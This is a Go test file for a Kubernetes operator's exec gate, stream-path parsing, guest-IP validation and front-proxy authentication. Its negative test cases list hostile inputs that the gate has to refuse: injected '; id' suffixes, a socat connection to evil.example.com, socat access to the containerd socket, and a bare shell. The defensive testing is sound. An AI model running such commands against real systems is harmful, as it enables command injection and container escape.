package subresources

import (
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"regexp"
	"strings"
	"testing"

	swiftv1alpha1 "github.com/kubeswift-io/kubeswift/api/swift/v1alpha1"
)

// gateRegexes reads the patterns kubeswift-controller-exec-gate allows, from
// the chart, so the bridges and the gate cannot drift apart.
func gateRegexes(t *testing.T) []*regexp.Regexp {
	t.Helper()
	b, err := os.ReadFile("../../charts/kubeswift/templates/controller-manager/subresources.yaml")
	if err != nil {
		t.Fatal(err)
	}
	var out []*regexp.Regexp
	for _, m := range regexp.MustCompile(`matches\(r'([^']+)'\)`).FindAllStringSubmatch(string(b), -1) {
		out = append(out, regexp.MustCompile(m[1]))
	}
	if len(out) != 2 {
		t.Fatalf("want 2 gate patterns in the chart, got %d", len(out))
	}
	return out
}

func allowed(res []*regexp.Regexp, cmd string) bool {
	for _, re := range res {
		if re.MatchString(cmd) {
			return true
		}
	}
	return false
}

func TestBridgesPassTheGate(t *testing.T) {
	res := gateRegexes(t)
	for _, cmd := range []string{
		ConsoleBridge("field-testing", "vm-1"),
		ConsoleBridge("a", "b.c"),
		PortBridge(netip.MustParseAddr("192.168.99.10"), 22),
		PortBridge(netip.MustParseAddr("10.244.3.7"), 65535),
	} {
		if !allowed(res, cmd) {
			t.Errorf("gate refuses the bridge %q", cmd)
		}
	}
	for _, cmd := range []string{
		ConsoleBridge("ns", "x") + "; id",
		"exec socat - TCP4:192.168.99.10:22; id",
		"exec socat - TCP4:evil.example.com:22",
		"exec socat - UNIX-CONNECT:/run/containerd/containerd.sock",
		"exec socat - TCP4:192.168.99.10:22,fork",
		"sh",
	} {
		if allowed(res, cmd) {
			t.Errorf("gate allows %q", cmd)
		}
	}
}

func TestParseStreamPath(t *testing.T) {
	base := "/apis/" + Group + "/" + Version + "/namespaces/"
	for path, want := range map[string]string{
		base + "ns/swiftguests/vm/console":     "ns vm console",
		base + "ns/swiftguests/vm/portforward": "ns vm portforward",
		base + "ns/swiftguests/vm/exec":        "",
		base + "ns/swiftsandboxes/vm/console":  "",
		base + "ns/swiftguests/vm":             "",
		base + "ns/swiftguests/vm/console/x":   "",
		base + "/swiftguests/vm/console":       "",
	} {
		ns, name, sub, ok := parseStreamPath(path)
		got := ""
		if ok {
			got = strings.Join([]string{ns, name, sub}, " ")
		}
		if got != want {
			t.Errorf("%s: got %q want %q", path, got, want)
		}
	}
}

func TestGuestIP(t *testing.T) {
	g := func(ip string) *swiftv1alpha1.SwiftGuest {
		x := &swiftv1alpha1.SwiftGuest{}
		if ip != "" {
			x.Status.Network = &swiftv1alpha1.GuestNetworkStatus{PrimaryIP: ip}
		}
		return x
	}
	if ip, err := guestIP(g("192.168.99.12")); err != nil || ip.String() != "192.168.99.12" {
		t.Errorf("good IP: %v %v", ip, err)
	}
	for _, bad := range []string{"", "127.0.0.1", "0.0.0.0", "fd00::1", "224.0.0.1", "192.168.99.12; id", "host"} {
		if _, err := guestIP(g(bad)); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
}

func TestStreamsNeedTheAPIServer(t *testing.T) {
	s := &Server{}
	s.proxy.Store(&frontProxy{userHeaders: []string{"X-Remote-User"}})
	req := httptest.NewRequest(http.MethodGet, "/apis/"+Group+"/"+Version+"/namespaces/ns/swiftguests/vm/console", nil)
	req.Header.Set("X-Remote-User", "system:admin")
	rec := httptest.NewRecorder()
	s.handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("a request without the front-proxy certificate got %d, want 401", rec.Code)
	}
	rec = httptest.NewRecorder()
	s.handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/apis/"+Group+"/"+Version, nil))
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "swiftguests/console") {
		t.Fatalf("discovery: %d %s", rec.Code, rec.Body.String())
	}
}
